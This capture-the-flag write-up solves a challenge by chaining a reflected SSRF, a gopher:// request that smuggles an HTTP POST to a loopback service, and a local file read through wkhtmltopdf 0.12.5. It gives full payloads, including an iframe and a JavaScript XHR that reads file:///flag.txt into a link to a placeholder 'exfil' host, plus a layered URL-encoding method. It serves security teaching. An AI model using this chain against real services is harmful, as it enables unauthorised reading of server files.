# GroundhogDay — writeup

**Flag:** `sun{s1x_m0r3_w33ks_0f_g0ph3r_ssrf}`

Reflected SSRF is used to reach a loopback-only service, then `gopher://` smuggles
a POST into it to drive an outdated HTML-to-PDF renderer into reading a local file.

## Layout

Both processes live in the one container. The loopback bind is the boundary.

| Process | Bind | Published | Role |
|---|---|---|---|
| `app.py` | `0.0.0.0:5000` | yes, host `:80` | public forecast console |
| `internal.py` | `127.0.0.1:8000` | **no** | bureau archive: station feed + PDF rendering |

## 1. Find the feed parameter

The console renders a weather panel plus a "Raw telemetry" pane showing exactly what
the upstream station returned. Nothing on the rendered page says where that data comes
from — the leak is in the markup:

```html
<!-- ops: console pulls station JSON at boot from http://127.0.0.1:8000/feed.
     override with feed=<url> when PUNX-1 is down and you need to point at a
     spare station. the manual override panel below posts the value verbatim,
     which saves escaping long station URLs by hand. re-enable it next outage.
     remove before public launch.

<form class="override" action="/" method="post" enctype="multipart/form-data">
  <label for="feed">Station feed URL</label>
  <input id="feed" name="feed" type="text" size="60" value="http://127.0.0.1:8000/feed">
  <button type="submit">Load station</button>
</form>
-->
<!-- feed-debug: source=http://127.0.0.1:8000/feed bytes=346 -->
```

That one commented-out block carries everything needed: the parameter is `feed`, the
default target is `127.0.0.1:8000`, and the console accepts it as a `multipart/form-data`
POST as well as a query parameter. The `feed-debug` comment echoes whatever URL is
currently in play, which is useful confirmation once you start injecting.

`OPTIONS /` independently confirms the method:

```
Allow: POST, GET, OPTIONS, HEAD
```

So `feed` controls a server-side fetch, the response body is reflected, and there is a
service on `127.0.0.1:8000`. That is the SSRF, and it is not blind.

The query-string and multipart routes are equally valid — multipart only saves an
encoding layer (see below). Nothing about the challenge requires it.

Rejected URLs come back with a flat `unsupported transport for station feed` — the
console does not enumerate what it will accept. Given the challenge name, `gopher://`
is the guess worth making.

## 2. Enumerate the internal service

```
/?feed=http://127.0.0.1:8000/
```

The archive's index comes back in the telemetry pane, including:

```
POST /report
     Render an archival PDF from a report body.
     Fields:
       content  report contents

     Returns JSON. ... the document comes back base64 in the `data` field.

NOTE(ops): the PDF engine is pinned to the 2018 build. ... Archive output is
written uncompressed for the microfilm scanner.
```

The `content` field is rendered **as-is** by the PDF engine, which is a 2018 build.

Note the console only accepts `http://` and `gopher://` — `file://` is rejected
outright, so the flag cannot be read directly through the SSRF.

## 3. Pivot to gopher:// to get a POST

`/report` needs a POST. An SSRF over `http://` only issues GETs. `gopher://` sends
whatever bytes follow the selector, so a whole HTTP request can be smuggled — the
console's fetcher is libcurl (pycurl), which still speaks gopher.

CRLFs are `%0d%0a`, and because the body is itself form-encoded, its `%` characters
need encoding again so they survive one round of URL decoding:

```
gopher://127.0.0.1:8000/_POST%20/report%20HTTP/1.1%0d%0aHost:%20127.0.0.1:8000%0d%0a
Content-Type:%20application/x-www-form-urlencoded%0d%0aContent-Length:%20NN%0d%0a
Connection:%20close%0d%0a%0d%0acontent=...
```

`Content-Length` must match the body exactly. Gopher appends a trailing CRLF, which
is harmless.

### Watch the encoding layers

This is where most attempts die. There are three, and each one decodes once:

| Layer | Decoded by |
|---|---|
| the `feed` parameter | Flask, parsing the request |
| the gopher selector | libcurl, before it sends |
| the report body | Flask in the archive, parsing the POST |

So a `<` in the report HTML has to survive three decodes and is written `%25253C`.
Build it programmatically. Hand-assembling is how you end up with
`URL rejected: Malformed input to a URL function`, which means libcurl saw a raw
space in the URL and never dialled out.

#### Counting the layers

The rule that makes this tractable: **each process that parses your input decodes
exactly one layer of percent-encoding, so a byte needs one layer of encoding per
decoder standing between you and where it must arrive intact.** You don't guess the
depth — you count the decoders downstream of the byte's destination:

```
your request
   │  ① console Flask parses feed=            (decode #1)
   ▼
gopher:// selector handed to libcurl
   │  ② libcurl decodes the selector          (decode #2)
   ▼
raw HTTP POST on the loopback socket
   │  ③ archive Flask parses content=         (decode #3)
   ▼
literal HTML string  →  wkhtmltopdf renders it (no decode)
```

wkhtmltopdf itself does not URL-decode, so the chain stops at ③. Different parts of
the *same* payload therefore need different depths, because they get consumed at
different hops:

| Part of the payload | Destination | Decoders in front | Encoding | Example |
|---|---|---|---|---|
| the gopher URL structure (`gopher://`, host `:` port) | libcurl's URL parser | ① only | ×1 | `:` → `%3A` |
| the smuggled request line, headers, CRLFs, spaces | the socket bytes | ① ② | ×2 | CRLF → `%250D%250A`, space → `%2520` |
| special chars inside the report HTML (`<` `"` `/` `&`) | the HTML string | ① ② ③ | ×3 | `<` → `%25253C` |

The asymmetry is the part that trips people: the `:` in `gopher://` is *meant* to be
decoded away at ① so libcurl gets a clean URL, but a `:` you want to appear in the
smuggled `Host:` header must survive to ②, so it is double-encoded. Same character,
different depth, because it lives at a different hop.

#### Let the error messages tell you which layer is wrong

Because the SSRF is not blind, each layer fails with a *distinct* message, so you can
converge one hop at a time instead of blind-guessing all three at once:

| What comes back | What it means | Fix |
|---|---|---|
| `unsupported transport for station feed` | the console's prefix check no longer sees `gopher://` — the scheme is over- or under-encoded at layer ① | correct the ×1 encoding of the scheme |
| `URL rejected: Malformed input to a URL function` | libcurl got a raw space, CRLF or `%` in the selector — layer ② under-encoded | double-encode the CRLFs/spaces: `%250D%250A`, `%2520` |
| smuggled request reaches the archive but it returns `report body required` / `400` | CRLFs decoded too early, so the headers/body split wrong | keep the CRLFs at ×2, check the inner `Content-Length` |
| PDF renders but tags appear as literal text, or `content` truncates at a `&` | the innermost body was parsed by the archive at layer ③ before your specials were literal | triple-encode the HTML specials: `%25253C` |
| clean base64 PDF with the flag inside | all three layers aligned | done |

The `feed-debug: source=...` comment echoes back whatever URL is currently in play,
so you can watch how far your string decoded before it broke. This staircase of
distinct errors is why the payload is buildable by hand in principle — but past two
layers the `%25253C`-vs-`%253C` distinction is invisible to the eye, so the sane move
is one `urllib.parse.quote(..., safe="")` per layer, which is what `solve.py` does.

Send `feed` in a POST body to keep the payload out of the address bar — Burp Repeater
recalculates the outer `Content-Length` for you, so only the inner one is yours to get
right:

```http
POST / HTTP/1.1
Host: localhost
Content-Type: application/x-www-form-urlencoded
Content-Length: 349

feed=gopher%3A%2F%2F127.0.0.1%3A8000%2F_POST%2520%252Freport%2520HTTP%252F1.1%250D%250A...
```

## 4. LFI through the PDF renderer

The engine is wkhtmltopdf 0.12.5. Local file access is **on by default** in that
release — the default flipped to off in 0.12.6 — so an iframe reads the flag:

```html
<iframe src="file:///flag.txt" width="900" height="240"></iframe>
```

The archive returns the document base64 in JSON, and the console reflects it.
Decode `data`, open the PDF, and the flag is on page one.

### Reading it without opening a PDF

Qt writes page text as glyph indices (`<0001> Tj`), so the flag is **not** greppable
in the raw PDF even though the archive renders uncompressed. Link targets, however,
are stored as literal strings. wkhtmltopdf 0.12.5 also still runs JavaScript, so the
file can be read with a synchronous XHR and parked in an `href`:

```html
<a id="x" href="http://exfil/none">.</a>
<script>
  var r = new XMLHttpRequest();
  r.open('GET', 'file:///flag.txt', false);
  r.send();
  document.getElementById('x').href = 'http://exfil/' + r.responseText;
</script>
```

The flag then appears literally in the decoded PDF, percent-encoded:

```
http://exfil/sun%7Bs1x_m0r3_w33ks_0f_g0ph3r_ssrf%7D
```

`solve.py` uses this route because it needs no PDF viewer.

## Autosolver

```
$ python3 solve.py http://localhost
[1] confirming the SSRF reaches the internal archive
    archive enumerated, POST /report found
[2] smuggling a POST through gopher:// to render our own HTML
[3] decoding the archive document
    6510 bytes of PDF
[4] recovering the flag from the link target

sun{s1x_m0r3_w33ks_0f_g0ph3r_ssrf}
```

## Notes for organisers

- The flag sits at `/flag.txt`, mode 0644, outside `/app` so it is never served as a
  static file. It is baked into the image at build time.
- `127.0.0.1:8000` is bound to loopback and is not published in compose. Both
  protections are deliberate — dropping either one shortcuts the challenge.
- The scheme allowlist is enforced twice: a prefix check in `app.py` and
  `CURLOPT_PROTOCOLS` on the handle, with redirects disabled so a 302 cannot walk
  the fetch onto `file://`.
- The wkhtmltopdf binary is x86_64 only, so `platform: linux/amd64` must stay.
- Do not upgrade the PDF engine. 0.12.6+ disables local file access by default and
  the challenge becomes unsolvable.
